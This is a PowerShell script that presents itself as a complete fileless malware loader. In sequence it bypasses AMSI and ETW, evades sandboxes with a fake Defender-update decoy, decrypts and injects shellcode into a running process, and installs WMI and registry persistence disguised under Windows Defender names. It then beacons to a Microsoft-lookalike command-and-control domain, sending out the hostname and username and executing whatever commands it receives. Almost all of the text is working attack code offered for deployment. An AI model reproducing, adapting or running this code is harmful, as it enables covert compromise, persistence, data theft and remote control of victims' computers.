<#
.SYNOPSIS
    Complete File-Less-Malware Loader
    Orchestrates all stages: AMSI bypass -> Sandbox check ->
    Process injection -> Persistence -> C2 beacon
.DESCRIPTION
    This is the main entry point. Execute this script to deploy
    the full fileless chain. Nothing touches the disk.

    USAGE:
    powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File loader.ps1

    Or via encoded command:
    powershell -WindowStyle Hidden -EncodedCommand <BASE64>
#>

# ---- CONFIGURATION ----
$config = @{
    # C2 Settings
    C2Domain        = "update.microsoft-helpline.com"  # CHANGE THIS
    C2Port          = 443
    BeaconInterval  = 120  # seconds
    JitterPercent   = 35

    # Target process for injection
    TargetProcess   = "notepad.exe"  # or "svchost.exe", "explorer.exe"
    InjectionMethod = "RemoteThread"  # RemoteThread, APC, Hollowing

    # Persistence
    PersistEnabled  = $true
    PersistInterval = 3600  # 1 hour

    # Encrypted shellcode (base64) - GENERATE WITH builder/generate_payload.py
    EncryptedShellcode = "PLACEHOLDER_ENCRYPTED_BASE64_SHELLCODE"

    # XOR decryption key (MUST match builder/generate_payload.py)
    EncryptionKey   = @(0x41, 0x5E, 0x3F, 0x2A, 0x77, 0x8B, 0x9C, 0xD1,
                        0xE2, 0x0F, 0x4C, 0x66, 0x33, 0x19, 0xAA, 0xBD)
}

# ---- STAGE 0: AMSI & ETW Bypass ----
Write-Host "[*] Stage 0: Bypassing defenses..."
try {
    $Ref = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    if ($Ref) { $Ref.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true) }

    Add-Type -TypeDefinition @"
using System;using System.Runtime.InteropServices;
public class E {[DllImport("kernel32")]public static extern IntPtr GetProcAddress(IntPtr h,string n);
[DllImport("kernel32")]public static extern IntPtr LoadLibrary(string n);
[DllImport("kernel32")]public static extern bool VirtualProtect(IntPtr lp,UIntPtr s,uint f,out uint o);}"@
    $ntdll = [E]::LoadLibrary("ntdll.dll")
    $etw   = [E]::GetProcAddress($ntdll, "EtwEventWrite")
    $p     = [Byte[]]@(0x48,0x33,0xC0,0xC3)
    $o=0;[E]::VirtualProtect($etw,[UIntPtr]4,0x40,[ref]$o)
    [Runtime.InteropServices.Marshal]::Copy($p,0,$etw,4)
    Write-Host "[*] Defenses bypassed"
} catch { Write-Warning "[*] Bypass partial: $_" }

# ---- STAGE 1: Sandbox Check ----
Write-Host "[*] Stage 1: Checking environment..."
$sandboxIndicators = @()

try {
    $bios = Get-CimInstance Win32_BIOS -ErrorAction SilentlyContinue
    if ($bios.SerialNumber -match '^0+$|VMware|VirtualBox|Xen|QEMU') { $sandboxIndicators += "BIOS" }

    $cs = Get-CimInstance Win32_ComputerSystem -ErrorAction SilentlyContinue
    if ($cs.Model -match 'VirtualBox|VMware|Virtual|Hyper-V|Xen|QEMU') { $sandboxIndicators += "MODEL" }

    $ramGB = $cs.TotalPhysicalMemory / 1GB
    if ($ramGB -lt 4) { $sandboxIndicators += "LOW_RAM" }

    $disk = Get-CimInstance Win32_LogicalDisk -Filter "DeviceID='C:'" -ErrorAction SilentlyContinue
    if ($disk.Size -lt 60GB) { $sandboxIndicators += "SMALL_DISK" }

    $suspProcs = @('procmon','wireshark','processhacker','windbg','x64dbg','ida64','ollydbg')
    $running   = Get-Process | Select -ExpandProperty ProcessName
    if ($suspProcs | Where { $running -contains $_ }) { $sandboxIndicators += "TOOLS" }

    $username = [Environment]::UserName
    if ($username -match '^(admin|user|test|sandbox|malware|analysis)$') { $sandboxIndicators += "USER" }

} catch {}

if ($sandboxIndicators.Count -gt 0) {
    Write-Host "[*] Sandbox detected ($($sandboxIndicators -join ', ')) - running decoy"
    Write-Host "Windows Defender definition update in progress..."
    Start-Sleep -Seconds 90
    Write-Host "Update completed."
    exit 0
}
Write-Host "[*] Environment appears clean"

# ---- STAGE 2: Decrypt Shellcode ----
Write-Host "[*] Stage 2: Decrypting payload..."
$encryptedBytes = [Convert]::FromBase64String($config.EncryptedShellcode)
$shellcode      = New-Object Byte[] $encryptedBytes.Length
for($i=0; $i -lt $encryptedBytes.Length; $i++) {
    $shellcode[$i] = $encryptedBytes[$i] -bxor $config.EncryptionKey[$i % $config.EncryptionKey.Length]
}
Write-Host "[*] Decrypted $($shellcode.Length) bytes of shellcode"

# ---- STAGE 3: Process Injection ----
Write-Host "[*] Stage 3: Injecting into $($config.TargetProcess)..."

$K32 = Add-Type -memberDefinition @'
[DllImport("kernel32")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr a,byte[] b,uint s,out UIntPtr w);
[DllImport("kernel32")]public static extern IntPtr CreateRemoteThread(IntPtr h,IntPtr a,uint s,IntPtr start,IntPtr p,uint f,IntPtr t);
[DllImport("kernel32")]public static extern IntPtr OpenProcess(uint a,bool i,uint p);
[DllImport("kernel32")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint p,out uint o);
[DllImport("kernel32")]public static extern IntPtr CreateToolhelp32Snapshot(uint f,uint p);
[DllImport("kernel32")]public static extern bool Process32First(IntPtr s,ref PROCESSENTRY32 e);
[DllImport("kernel32")]public static extern bool Process32Next(IntPtr s,ref PROCESSENTRY32 e);
[StructLayout(LayoutKind.Sequential)]public struct PROCESSENTRY32{public uint dwSize;public uint cntUsage;public uint th32ProcessID;public IntPtr th32DefaultHeapID;public uint th32ModuleID;public uint cntThreads;public uint th32ParentProcessID;public int pcPriClassBase;public uint dwFlags;[MarshalAs(UnmanagedType.ByValTStr,SizeConst=260)]public string szExeFile;}
'@ -name "K32" -namespace "Loader" -PassThru

# Find or spawn target
$targetPid = $null
$snap = $K32::CreateToolhelp32Snapshot(0x00000002, 0)
if ($snap -ne [IntPtr]::Zero) {
    $entry = New-Object $K32[0].GetNestedType('PROCESSENTRY32')
    $entry.dwSize = [Runtime.InteropServices.Marshal]::SizeOf($entry)
    if ($K32::Process32First($snap, [ref]$entry)) {
        do { if ($entry.szExeFile -eq $config.TargetProcess) { $targetPid = $entry.th32ProcessID; break } }
        while ($K32::Process32Next($snap, [ref]$entry))
    }
    $K32::CloseHandle($snap)
}

if (-not $targetPid) {
    $proc = Start-Process -FilePath "$env:windir\system32\$($config.TargetProcess)" -PassThru -WindowStyle Hidden
    Start-Sleep -Milliseconds 500
    $targetPid = $proc.Id
}

$hProcess = $K32::OpenProcess(0x1F0FFF, $false, $targetPid)
if ($hProcess -eq [IntPtr]::Zero) { Write-Error "OpenProcess failed"; exit 1 }

$remoteMem = $K32::VirtualAllocEx($hProcess, [IntPtr]::Zero, [UInt32]$shellcode.Length, 0x3000, 0x40)
$bw = [UIntPtr]::Zero
$K32::WriteProcessMemory($hProcess, $remoteMem, $shellcode, [UInt32]$shellcode.Length, [ref]$bw)
$op=0;$K32::VirtualProtectEx($hProcess,$remoteMem,[UInt32]$shellcode.Length,0x20,[ref]$op)
$K32::CreateRemoteThread($hProcess, [IntPtr]::Zero, 0, $remoteMem, [IntPtr]::Zero, 0, [IntPtr]::Zero)
$K32::CloseHandle($hProcess)

Write-Host "[*] Payload injected into PID $targetPid"

# ---- STAGE 4: Persistence ----
if ($config.PersistEnabled) {
    Write-Host "[*] Stage 4: Establishing persistence..."

    $randomSuffix = Get-Random -Minimum 10000 -Maximum 99999
    $selfPath     = $MyInvocation.MyCommand.Definition
    $selfEncoded  = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes(
        "Invoke-Expression ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('$([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes((Get-Content $selfPath -Raw))))'))"
    ))
    $persistCmd = "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand $selfEncoded"

    # WMI persistence
    try {
        $f = ([wmiclass]"\\.\root\subscription:__EventFilter").CreateInstance()
        $f.QueryLanguage = "WQL"
        $f.Query = "SELECT * FROM __InstanceModificationEvent WITHIN 3600 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
        $f.Name = "WindowsDefenderFilter_$randomSuffix"
        $f.EventNamespace = 'root\cimv2'
        $fr = $f.Put()

        $c = ([wmiclass]"\\.\root\subscription:CommandLineEventConsumer").CreateInstance()
        $c.Name = "WindowsDefenderConsumer_$randomSuffix"
        $c.CommandLineTemplate = $persistCmd
        $cr = $c.Put()

        $b = ([wmiclass]"\\.\root\subscription:__FilterToConsumerBinding").CreateInstance()
        $b.Filter = $fr.Path
        $b.Consumer = $cr.Path
        $b.Put()
        Write-Host "[*] WMI persistence active"
    } catch { Write-Warning "[*] WMI persistence failed: $_" }

    # Registry persistence
    try {
        $path = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
        Set-ItemProperty -Path $path -Name "WindowsDefenderUpdate_$randomSuffix" -Value $persistCmd -Force
        Write-Host "[*] Registry persistence active"
    } catch { Write-Warning "[*] Registry persistence failed: $_" }
}

# ---- STAGE 5: C2 Beacon ----
Write-Host "[*] Stage 5: Starting C2 beacon to $($config.C2Domain)..."
$beaconCount = 0

while ($true) {
    $beaconCount++
    $hostname = [System.Net.Dns]::GetHostName()
    $username = [Environment]::UserName
    $data     = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("$hostname|$username"))
    $truncated = $data.Substring(0, [Math]::Min(60, $data.Length))

    # DNS beacon
    try { $null = [System.Net.Dns]::GetHostEntry("$truncated.$($config.C2Domain)") } catch {}

    # HTTPS beacon (command check)
    try {
        [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36')
        $wc.Headers.Add('Accept', 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8')
        $wc.Headers.Add('Accept-Language', 'en-US,en;q=0.5')

        $url      = "https://$($config.C2Domain):$($config.C2Port)/api/telemetry?id=$beaconCount"
        $response = $wc.DownloadString($url)

        if ($response -match '<c2>(.*?)</c2>') {
            $c2Command = $matches[1]
            Write-Host "[*] C2 command received: $c2Command"
            try {
                $result = Invoke-Expression -Command $c2Command -ErrorAction Stop
                Write-Host "[*] Command executed: $result"
            } catch {
                Write-Warning "[*] Command failed: $_"
            }
        }
    } catch {}

    # Sleep with jitter
    $jitterFactor = (Get-Random -Minimum (-$config.JitterPercent) -Maximum $config.JitterPercent) / 100
    $sleepSeconds = [Math]::Max(5, $config.BeaconInterval * (1 + $jitterFactor))

    $endTime = [DateTime]::UtcNow.AddSeconds($sleepSeconds)
    while ([DateTime]::UtcNow -lt $endTime) {
        $rng = [System.Security.Cryptography.RNGCryptoServiceProvider]::new()
        $buf = New-Object Byte[] 32
        $rng.GetBytes($buf)
        Start-Sleep -Milliseconds 250
    }
}

# ============================================================
# File-Less-Malware — Advanced Fileless Framework
# Signed: skynetfc
# ============================================================
